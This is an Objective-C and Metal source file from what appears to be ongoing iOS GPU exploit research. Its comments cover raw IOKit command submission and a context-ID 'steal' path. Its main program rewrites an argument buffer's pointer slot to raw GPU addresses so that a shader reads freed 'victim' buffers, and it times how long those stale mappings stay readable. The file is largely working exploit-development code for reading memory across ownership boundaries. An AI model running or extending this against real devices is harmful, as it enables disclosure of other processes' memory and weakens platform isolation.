// signal_steal — Path B decisive experiment using a PROVEN-CLEAN GPU command.
//
// Why this probe exists:
//   Session 15 proved (offline, byte-level) that the steal path
//   ep11 REMOVE_CTX_ID -> ep10 SET_CTX_ID issues ZERO GMMU TLB invalidation.
//   The remaining gap was "we need a GPU access that actually EXECUTES on a raw
//   connection". Metal AGXCL replay is dead (private rid tables). BUT Session 8/9
//   already proved a hand-built type 1 SignalEvent DOES execute on a raw connection
//   (MTLSharedEvent.signaledValue reached 42/777/888). That command touches no
//   Metal rid at all — it is the clean executable primitive we needed.
//
// Design:
//   Each of 64 raw connections submits ONE SignalEvent (clean, no fault expected).
//   Each connection owns its own MTLSharedEvent, so success is directly observable
//   from userspace via signaledValue — no syslog, no KRW, no GPU fault needed.
//
//   Two phases:
//     P1 (control): 1 connection, SignalEvent -> expect signaled + recoveryCount delta 0.
//     P2 (steal)  : 63 connections each SignalEvent (clean occupancy, refcount drops
//                   on completion instead of via GPU restart), then the 64th (thief)
//                   SignalEvent. Compare:
//                     - does the 64th still signal?  (steal happened, still functional)
//                     - recoveryCount delta         (clean vs fault occupancy)
//                     - victim's event still usable afterwards?
//
//   This replaces O1's 63 GPU restarts with 63 CLEAN completions, which preserves
//   GMMU/TLB state — exactly what the stale-translation hypothesis needs.
//
// Hard constraints: pure userspace, no KRW, never resubmit a victim GART,
// background queue + _exit(0), device stays 24A437.

#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdarg.h>
#include <mach/mach.h>
#include <time.h>

static double nowUs(void){ struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); return ts.tv_sec*1e6+ts.tv_nsec/1e3; }

static FILE* lf = NULL;
static void logline(const char* fmt, ...) {
    char buf[2048]; va_list ap; va_start(ap, fmt); vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    fprintf(stderr, "%s", buf);
    if (lf) { fprintf(lf, "%s", buf); fflush(lf); }
}

// Userspace GPU-restart oracle (works over network pairing, unlike idevicesyslog).
static uint64_t readRecoveryCount(void) {
    io_service_t acc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
    if (!acc) return UINT64_MAX;
    uint64_t val = UINT64_MAX;
    CFTypeRef v = IORegistryEntryCreateCFProperty(acc, CFSTR("PerformanceStatistics"), kCFAllocatorDefault, 0);
    if (v) {
        NSDictionary* d = (__bridge_transfer NSDictionary*)v;
        NSNumber* n = d[@"recoveryCount"];
        if (n) val = n.unsignedLongLongValue;
    }
    IOObjectRelease(acc);
    return val;
}

struct RawConn {
    io_connect_t c;
    uint64_t qid;
    uint32_t ridA, ridB;
    uint64_t vaA, vaB;
};

static int openRaw(io_service_t svc, RawConn* rc) {
    memset(rc, 0, sizeof(*rc));
    if (IOServiceOpen(svc, mach_task_self(), 1, &rc->c) != KERN_SUCCESS) return -1;
    uint8_t qIn[0x410] = {0}, qOut[16] = {0}; size_t qOutSz = 16;
    IOConnectCallMethod(rc->c, 6, NULL, 0, qIn, 0x410, NULL, NULL, qOut, &qOutSz);
    rc->qid = *(uint64_t*)qOut;
    uint64_t nsIn[2] = {0x100, 0x28}; uint8_t nOut[16] = {0}; size_t nOutSz = 16;
    IOConnectCallMethod(rc->c, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz);
    uint64_t nqId = *(uint32_t*)(nOut + 8);
    uint64_t bIn[2] = {rc->qid, nqId};
    IOConnectCallMethod(rc->c, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL);
    uint64_t in2[2] = {1, 0x10000}; uint8_t oA[16] = {0}, oB[16] = {0}; size_t sA = 16, sB = 16;
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oA, &sA);
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oB, &sB);
    rc->vaA = *(uint64_t*)oA; rc->ridA = *(uint32_t*)(oA + 12);
    rc->vaB = *(uint64_t*)oB; rc->ridB = *(uint32_t*)(oB + 12);
    return 0;
}

// PROVEN recipe (Session 8/9): type 1 segment directory + 24-byte SignalEvent.
//   shA: {u32 op=3, u32 size=0x18, u32 eventPort, pad, u64 value}
//   shB: {+8 count=1, +0xc ctrl=0xc0000001, +0x10 start=0, +0x14 end=0x18}
static uint64_t submitSignal(RawConn* rc, uint32_t evPort, uint64_t value) {
    memset((void*)rc->vaA, 0, 0x1000);
    memset((void*)rc->vaB, 0, 0x1000);
    uint8_t* a = (uint8_t*)rc->vaA;
    *(uint32_t*)(a + 0)  = 3;
    *(uint32_t*)(a + 4)  = 0x18;
    *(uint32_t*)(a + 8)  = evPort;
    *(uint64_t*)(a + 16) = value;
    uint8_t* b = (uint8_t*)rc->vaB;
    *(uint32_t*)(b + 8)    = 1;
    *(uint32_t*)(b + 12)   = 0xc0000001;
    *(uint32_t*)(b + 0x10) = 0;
    *(uint32_t*)(b + 0x14) = 0x18;
    uint8_t rec[0x40] = {0};
    *(uint32_t*)rec = rc->ridA; *(uint32_t*)(rec + 4) = rc->ridB;
    uint64_t si[4] = {rc->qid, 0, 1, 0x40}; uint64_t so[1] = {0}; uint32_t soc = 1;
    IOConnectCallMethod(rc->c, 25, si, 4, rec, 0x40, so, &soc, NULL, NULL);
    return so[0];
}


static id<MTLDevice> gDev;
static id<MTLCommandQueue> gMQ;
static id<MTLComputePipelineState> gPSO;

static int setupMetal(void) {
    gDev = MTLCreateSystemDefaultDevice();
    if (!gDev) return -1;
    gMQ = [gDev newCommandQueue];
    if (!gMQ) return -1;
    // kernel: out[i] = in[i]  (plain copy, so a cross-owner hit shows up as
    // someone else's canary instead of ours)
    NSString* src = @"#include <metal_stdlib>\nusing namespace metal;\n"
                     "kernel void cp(device const uint* in [[buffer(0)]],\n"
                     "               device uint* out [[buffer(1)]],\n"
                     "               uint gid [[thread_position_in_grid]]) {\n"
                     "  out[gid] = in[gid];\n}\n";
    NSError* err = nil;
    id<MTLLibrary> lib = [gDev newLibraryWithSource:src options:nil error:&err];
    if (!lib) { logline("Metal lib err=%s\n", err.description.UTF8String); return -1; }
    id<MTLFunction> fn = [lib newFunctionWithName:@"cp"];
    if (!fn) return -1;
    gPSO = [gDev newComputePipelineStateWithFunction:fn error:&err];
    if (!gPSO) { logline("PSO err=%s\n", err.description.UTF8String); return -1; }
    return 0;
}

// Real Metal compute copy: reads src buffer into dst buffer. Metal tracks
// residency for both, so no eviction ambiguity.
static int metalCopy(id<MTLBuffer> srcB, id<MTLBuffer> dstB, NSUInteger n) {
    id<MTLCommandBuffer> cb = [gMQ commandBuffer];
    if (!cb) return -1;
    id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
    if (!en) return -1;
    [en setComputePipelineState:gPSO];
    [en setBuffer:srcB offset:0 atIndex:0];
    [en setBuffer:dstB offset:0 atIndex:1];
    NSUInteger tg = MIN((NSUInteger)64, n);
    [en dispatchThreads:MTLSizeMake(n,1,1) threadsPerThreadgroup:MTLSizeMake(tg,1,1)];
    [en endEncoding];
    [cb commit];
    [cb waitUntilCompleted];
    return (cb.status == MTLCommandBufferStatusCompleted) ? 0 : -1;
}


// ARGBUF_GVA — Session 21. The bottleneck was mis-stated by us.
//
// FIRST-PRINCIPLES REFRAME (external evidence, not guesswork):
//   "clean"      = property of WHERE THE COMMAND STREAM COMES FROM
//   "reads mem"  = property of WHERE THE DATA POINTER COMES FROM
// These are ORTHOGONAL. We kept hunting for one command id satisfying both,
// which is the same carrier-vs-property error corrected in Session 19.
//
// External fine-grained sources pulled this round:
//  - Kurt-228/ios27-research docs/agx_queue_execution.md §8.6 (final verdict):
//    a hand-built raw sel-25 stream can NEVER execute. The packed device
//    command stream grammar lives ONLY in the AGXMetal userland encoders;
//    the kext's parseAndValidate checks bounds/counters, not semantics.
//    => decoding id=2/id=4 layouts further is a dead end. Stop.
//  - Kurt-228 docs/agx_blit_stream.md: even Metal's blit COPY is a CDM compute
//    dispatch running the built-in MSL kernel copy_buffer; src/dst GPUVAs ride
//    in a driver table. So "a GPU command that reads memory" IS a compute pass.
//  - kevinisgoated24-spec/KernelResearch metal_fuzz.swift: Metal argument
//    buffers ENCODE GPU RESOURCE HANDLES = raw 64-bit buffer GPU VAs. A shader
//    reading through the argument buffer makes the GPU dereference those VAs.
//  - rowanwang67 runtime_validation/UAT_DEKKER...: sel 8 with inb+32 (requested
//    GVA) and inb+40 (length) non-zero triggers IOGPUResource::mapAtAddressLength
//    fixed-address mapping; they then read those fixed GVAs with GPU COMPUTE.
//    Accepted fixed-GVA window on p_uc: [0x1600000000, 0x8000000000), high
//    alignment (4GB multiples pass). sel 11 mode 5 = make-resident.
//
// => THE ANSWER: generate the command stream with the LEGAL Metal encoder
//    (so it executes cleanly), and supply the address by rewriting the
//    argument buffer's .pointer slot to our raw GVA (so it reads OUR address).
//    Two orthogonal properties satisfied by two different means. No new
//    kernel command id needed, no entitlement, no KRW.
//
// This probe PROVES the mechanism in stages, each with a hard gate:
//   P0  argument-buffer pointer slot really is a raw GPU VA (sentinel scan)
//   P1  baseline: shader reads through argBuf -> must return our own canary
//   P2  rewrite the slot to a SECOND buffer's VA -> must return THAT canary
//       (proves the GPU dereferences the slot value, not a cached binding)
//   P3  fixed-GVA raw resource via sel 8 (inb+32/+40), then rewrite slot to it
//       -> real GPU read of a raw fixed GVA, clean, no block replay.
// Every stage checks recoveryCount delta and command-buffer status.

static id<MTLComputePipelineState> gArgPSO;

static int setupArgPSO(void) {
    // Shader dereferences the pointer INSIDE the argument buffer.
    NSString* src = @"#include <metal_stdlib>\nusing namespace metal;\n"
                     "struct Args { device const uint* p; };\n"
                     "kernel void rd(device Args& a [[buffer(0)]],\n"
                     "               device uint* out [[buffer(1)]],\n"
                     "               uint gid [[thread_position_in_grid]]) {\n"
                     "  out[gid] = a.p[gid];\n"
                     "}\n";
    NSError* err=nil;
    id<MTLLibrary> lib=[gDev newLibraryWithSource:src options:nil error:&err];
    if(!lib){ logline("argPSO lib err=%s\n", err.description.UTF8String); return -1; }
    id<MTLFunction> fn=[lib newFunctionWithName:@"rd"];
    if(!fn) return -1;
    gArgPSO=[gDev newComputePipelineStateWithFunction:fn error:&err];
    if(!gArgPSO){ logline("argPSO err=%s\n", err.description.UTF8String); return -1; }
    return 0;
}

// Read N uints THROUGH the argument buffer into dst. Legal Metal submission.
static int argRead(id<MTLBuffer> argBuf, id<MTLBuffer> dst, NSUInteger n, int* outStatus){
    id<MTLCommandBuffer> cb=[gMQ commandBuffer];
    id<MTLComputeCommandEncoder> en=[cb computeCommandEncoder];
    [en setComputePipelineState:gArgPSO];
    [en setBuffer:argBuf offset:0 atIndex:0];
    [en setBuffer:dst offset:0 atIndex:1];
    // make both the argBuf and dst resident; the TARGET is reached only via the
    // encoded pointer, which is exactly the mechanism under test.
    [en useResource:argBuf usage:MTLResourceUsageRead];
    NSUInteger tg=MIN((NSUInteger)64,n);
    [en dispatchThreads:MTLSizeMake(n,1,1) threadsPerThreadgroup:MTLSizeMake(tg,1,1)];
    [en endEncoding];
    [cb commit];
    [cb waitUntilCompleted];
    if(outStatus) *outStatus=(int)cb.status;
    return (cb.status==MTLCommandBufferStatusCompleted)?0:-1;
}

// GART_SPAN — Session 24. Static-directed, first-principles window measurement.
//
// What our own kernelcache disasm established this round (no upstream porting):
//   IOGPUFamily parses boot-args iogpu_gart_interval_ms / iogpu_gart_timeout_ms
//   (defaults: interval 250ms, timeout 1000ms via property fallbacks 0xfa/0x4b).
//   The reclaim worker (0xa096558) walks a RING of buckets (0x60 array, 0x68
//   count, 0x6c cursor). Each tick (0xa096750) advances the cursor by
//   elapsed/interval and stamps buckets with (tick + timeout_ticks). An entry
//   is reclaimable when its stamp <= current tick (0xa096660..0xa096674).
//   Reclaim of one entry: 0xa077528 -> CAS state 2->? -> 0xa07820c -> per-page
//   0xa0b3bfc -> SPTM dispatch tag 0x85180075 (unmap family; sibling 0x71=map).
//   => Freed buffer teardown is DELAYED by design: bucket stamp = free_tick +
//      timeout/interval ticks, scanned once per interval. Expected window:
//      ~timeout (1s default) + up to one interval (250ms) of scan phase.
//   BUT va_reuse Q2 saw >=10s persistence. Two hypotheses to separate:
//     H1: the entry never enters the reclaim ring on plain release (only on
//         purge/evict), so the window is unbounded until some other trigger.
//     H2: it enters but our reads keep it alive (reader touches = re-stamp).
//
// Design (all legal carriers, proven oracle):
//   P1: free victim, then sample WITHOUT any GPU read of the victim VA for a
//       long quiet period (30s), sampling only at sparse points (each sample
//       is one 64-thread read; between samples only control reads on ctrl).
//       If H2 (reads re-stamp), sparse sampling should see the drop.
//   P2: same but with heavy UNRELATED GPU churn (copies on other buffers) to
//       drive ticks forward; sample sparsely.
//   P3: free victim then immediately allocate a DIFFERENT-SIZE buffer (avoid
//       LIFO reuse of the same VA) and check whether the old VA drops while
//       the new allocation lives elsewhere.
//   Hard gates: control read each sample; recoveryCount must stay flat.

static int rdg(id<MTLBuffer> argBuf,uint8_t* ap,int off,uint64_t gva,
               id<MTLBuffer> dst,NSUInteger N,uint32_t can,int* h,int* z,int* o,int* st){
    *(uint64_t*)(ap+off)=gva;
    memset(dst.contents,0,N*sizeof(uint32_t));
    int ok=argRead(argBuf,dst,N,st);
    uint32_t* dp=(uint32_t*)dst.contents;
    int a=0,b=0,c=0;
    for(NSUInteger i=0;i<N;i++){uint32_t v=dp[i];
        if(v==(can|i))a++; else if(v==0)b++; else c++;}
    *h=a;*z=b;*o=c; return ok;
}
static uint64_t gvag(id<MTLBuffer> b, MTLArgumentDescriptor* d, int off){
    id<MTLBuffer> sc=[gDev newBufferWithLength:64 options:MTLResourceStorageModeShared];
    memset(sc.contents,0x55,64);
    id<MTLArgumentEncoder> a=[gDev newArgumentEncoderWithArguments:@[d]];
    [a setArgumentBuffer:sc offset:0]; [a setBuffer:b offset:0 atIndex:0];
    return *(uint64_t*)((uint8_t*)sc.contents+off);
}
static void fillg(id<MTLBuffer> priv,id<MTLBuffer> stage,size_t bytes){
    id<MTLCommandBuffer> cb=[gMQ commandBuffer];
    id<MTLBlitCommandEncoder> be=[cb blitCommandEncoder];
    [be copyFromBuffer:stage sourceOffset:0 toBuffer:priv destinationOffset:0 size:bytes];
    [be endEncoding]; [cb commit]; [cb waitUntilCompleted];
}

static void run(void){
    NSString *docs=NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,NSUserDomainMask,YES).firstObject;
    lf=fopen([[docs stringByAppendingPathComponent:@"gart_span.log"] UTF8String],"w");
    logline("GART_SPAN begin — sparse-sample teardown window (static: interval 250ms, timeout 1000ms)\n");
    if(setupMetal()!=0||setupArgPSO()!=0){logline("setup fail\n");fclose(lf);_exit(1);}
    uint64_t r0=readRecoveryCount();
    const NSUInteger N=64; const size_t BYTES=N*sizeof(uint32_t);
    const uint32_t MINE=0xAAAA0000u, VC=0x33330000u;
    MTLArgumentDescriptor* d=[MTLArgumentDescriptor argumentDescriptor];
    d.index=0; d.dataType=MTLDataTypePointer; d.access=MTLArgumentAccessReadOnly;
    id<MTLBuffer> ctrl=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    id<MTLBuffer> dst=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    id<MTLBuffer> stage=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    for(NSUInteger i=0;i<N;i++) ((uint32_t*)ctrl.contents)[i]=MINE|i;
    id<MTLBuffer> argBuf=[gDev newBufferWithLength:64 options:MTLResourceStorageModeShared];
    memset(argBuf.contents,0x55,64);
    id<MTLArgumentEncoder> ae=[gDev newArgumentEncoderWithArguments:@[d]];
    [ae setArgumentBuffer:argBuf offset:0]; [ae setBuffer:ctrl offset:0 atIndex:0];
    uint8_t* ap=(uint8_t*)argBuf.contents;
    int off=0; for(int q=0;q<8;q++){ if(*(uint64_t*)(ap+q*8)!=0x5555555555555555ULL){off=q*8;break;} }
    uint64_t ctrlGVA=*(uint64_t*)(ap+off);
    int h,z,o,st;
    rdg(argBuf,ap,off,ctrlGVA,dst,N,MINE,&h,&z,&o,&st);
    logline("GATE control hit=%d/%lu rec=%llu\n",h,(unsigned long)N,(unsigned long long)r0);
    if(h!=(int)N){logline("GATE FAIL\n");fclose(lf);_exit(2);}

    // ---- P1: quiet sparse sampling, 30s, NO churn ----
    uint64_t vGVA=0;
    @autoreleasepool {
        id<MTLBuffer> V=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModePrivate];
        vGVA=gvag(V,d,off);
        for(NSUInteger i=0;i<N;i++) ((uint32_t*)stage.contents)[i]=VC|i;
        fillg(V,stage,BYTES);
        rdg(argBuf,ap,off,vGVA,dst,N,VC,&h,&z,&o,&st);
        logline("P1 victim GVA=%#llx pre-free hit=%d\n",(unsigned long long)vGVA,h);
        if(h!=(int)N){logline("P1 GATE FAIL\n");fclose(lf);_exit(3);}
        V=nil;
    }
    const int ms1[]={500,1000,2000,4000,8000};
    int prev=0, firstDrop=-1;
    for(int i=0;i<5;i++){
        int wait=ms1[i]-prev; prev=ms1[i];
        if(wait>0) usleep(wait*1000);
        rdg(argBuf,ap,off,vGVA,dst,N,VC,&h,&z,&o,&st);
        const char* tag=(h==(int)N)?"MAPPED":(z==(int)N)?"ZERO":"OTHER";
        logline("P1 +%dms hit=%d zero=%d other=%d %s\n",ms1[i],h,z,o,tag);
        if(h!=(int)N&&firstDrop<0){firstDrop=ms1[i];logline("P1 FIRST DROP +%dms\n",ms1[i]);}
        rdg(argBuf,ap,off,ctrlGVA,dst,N,MINE,&h,&z,&o,&st);
        if(h!=(int)N){logline("P1 control broken +%dms stop\n",ms1[i]);break;}
        uint64_t rc=readRecoveryCount();
        if(rc!=r0){logline("P1 ABORT recDelta=%lld\n",(long long)(rc-r0));break;}
    }
    logline("P1 VERDICT firstDrop=%dms\n",firstDrop);

    // ---- P2: churn-driven ticks, sparse sampling, 20s ----
    uint64_t v2=0;
    @autoreleasepool {
        id<MTLBuffer> V=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModePrivate];
        v2=gvag(V,d,off);
        for(NSUInteger i=0;i<N;i++) ((uint32_t*)stage.contents)[i]=VC|i;
        fillg(V,stage,BYTES);
        rdg(argBuf,ap,off,v2,dst,N,VC,&h,&z,&o,&st);
        logline("P2 victim GVA=%#llx pre-free hit=%d\n",(unsigned long long)v2,h);
        V=nil;
    }
    // churn buffers pre-allocated (no new allocs during window)
    id<MTLBuffer> ch1=[gDev newBufferWithLength:1<<20 options:MTLResourceStorageModePrivate];
    id<MTLBuffer> ch2=[gDev newBufferWithLength:1<<20 options:MTLResourceStorageModePrivate];
    id<MTLBuffer> chS=[gDev newBufferWithLength:1<<20 options:MTLResourceStorageModeShared];
    memset(chS.contents,0x5a,1<<20);
    const int ms2[]={1000,2000,4000};
    prev=0; int firstDrop2=-1;
    double t0=nowUs();
    for(int i=0;i<3;i++){
        int wait=ms2[i]-prev; prev=ms2[i];
        double deadline=nowUs()+wait*1000.0;
        while(nowUs()<deadline){
            fillg(ch1,chS,1<<20); fillg(ch2,ch1,1<<20);  // ~2MB copies per iter
        }
        rdg(argBuf,ap,off,v2,dst,N,VC,&h,&z,&o,&st);
        const char* tag=(h==(int)N)?"MAPPED":(z==(int)N)?"ZERO":"OTHER";
        logline("P2 +%dms hit=%d zero=%d other=%d %s\n",ms2[i],h,z,o,tag);
        if(h!=(int)N&&firstDrop2<0){firstDrop2=ms2[i];logline("P2 FIRST DROP +%dms\n",ms2[i]);}
        rdg(argBuf,ap,off,ctrlGVA,dst,N,MINE,&h,&z,&o,&st);
        if(h!=(int)N){logline("P2 control broken stop\n");break;}
        uint64_t rc=readRecoveryCount();
        if(rc!=r0){logline("P2 ABORT recDelta=%lld\n",(long long)(rc-r0));break;}
    }
    logline("P2 VERDICT firstDrop=%dms (churn %.1fs wall)\n",firstDrop2,(nowUs()-t0)/1e6);

    // ---- P3: different-size realloc to dodge LIFO, watch old VA ----
    uint64_t v3=0;
    @autoreleasepool {
        id<MTLBuffer> V=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModePrivate];
        v3=gvag(V,d,off);
        for(NSUInteger i=0;i<N;i++) ((uint32_t*)stage.contents)[i]=VC|i;
        fillg(V,stage,BYTES);
        rdg(argBuf,ap,off,v3,dst,N,VC,&h,&z,&o,&st);
        logline("P3 victim GVA=%#llx pre-free hit=%d\n",(unsigned long long)v3,h);
        V=nil;
    }
    id<MTLBuffer> big=[gDev newBufferWithLength:(1<<20)+4096 options:MTLResourceStorageModePrivate];
    uint64_t bigVA=gvag(big,d,off);
    logline("P3 big GVA=%#llx (reuse of victim? %s)\n",(unsigned long long)bigVA,(bigVA==v3)?"YES":"no");
    const int ms3[]={500,1500,3000};
    prev=0; int firstDrop3=-1;
    for(int i=0;i<3;i++){
        int wait=ms3[i]-prev; prev=ms3[i];
        if(wait>0) usleep(wait*1000);
        rdg(argBuf,ap,off,v3,dst,N,VC,&h,&z,&o,&st);
        const char* tag=(h==(int)N)?"MAPPED":(z==(int)N)?"ZERO":"OTHER";
        logline("P3 +%dms hit=%d zero=%d other=%d %s\n",ms3[i],h,z,o,tag);
        if(h!=(int)N&&firstDrop3<0){firstDrop3=ms3[i];logline("P3 FIRST DROP +%dms\n",ms3[i]);}
        rdg(argBuf,ap,off,ctrlGVA,dst,N,MINE,&h,&z,&o,&st);
        if(h!=(int)N){logline("P3 control broken stop\n");break;}
    }
    logline("P3 VERDICT firstDrop=%dms\n",firstDrop3);
    uint64_t rz=readRecoveryCount();
    logline("FINAL recovery=%llu totalDelta=%lld\n",(unsigned long long)rz,(long long)(rz-r0));
    logline("GART_SPAN done\n");
    fclose(lf);_exit(0);
}
int main(void){@autoreleasepool{dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED,0),^{run();});dispatch_main();}return 0;}
